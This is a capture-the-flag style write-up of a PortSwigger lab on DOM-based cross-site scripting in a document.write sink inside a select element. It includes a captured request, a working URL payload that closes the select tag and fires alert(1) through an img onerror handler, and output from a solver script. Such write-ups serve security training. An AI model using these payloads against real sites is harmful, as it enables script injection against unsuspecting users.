# Lab: DOM XSS in document.write sink using source location.search inside a select element

### Instructions

This lab contains a DOM-based cross-site scripting vulnerability in the stock checker functionality. It uses the JavaScript d`ocument.write` function, which writes data out to the page. The `document.write` function is called with data from `location.search` which you can control using the website URL. The data is enclosed within a select element.

To solve this lab, perform a cross-site scripting attack that breaks out of the select element and calls the `alert` function. 

### Solution

Checking the stock on an item in the shop we see the following request being made:

```
POST /product/stock HTTP/2
Host: 0a49004103a5a5638087801000590037.web-security-academy.net
Cookie: session=bLZVZreYFMOGaYSxIESGg7ZdW1uCiXtG
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://0a49004103a5a5638087801000590037.web-security-academy.net/product?productId=1
Content-Type: application/x-www-form-urlencoded
Content-Length: 26
Origin: https://0a49004103a5a5638087801000590037.web-security-academy.net
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
Connection: keep-alive

productId=1&storeId=London
```

We can change the value of `storeId` to whatever we want and it seems to pass back differing responses.

Trying to replicate this in the browser and test for XSS we find we can trigger an alert with:

```
https://0a49004103a5a5638087801000590037.web-security-academy.net/product?productId=1&storeId=%22%3E%3C/select%3E%3Cimg%20src=1%20onerror=alert(1)%3E
```

This triggers an alert, which marks the lab as solved.

### Python Solution

See `xss_10.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_10_dom_xss_in_document.write_sink_using_source_location.search_inside_a_select_element]
└─$ python xss_10.py https://0a3200630394b506815ad9f9008400dd.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: "></select><img src=1 onerror=alert(1)>
[+] Lab solved!
```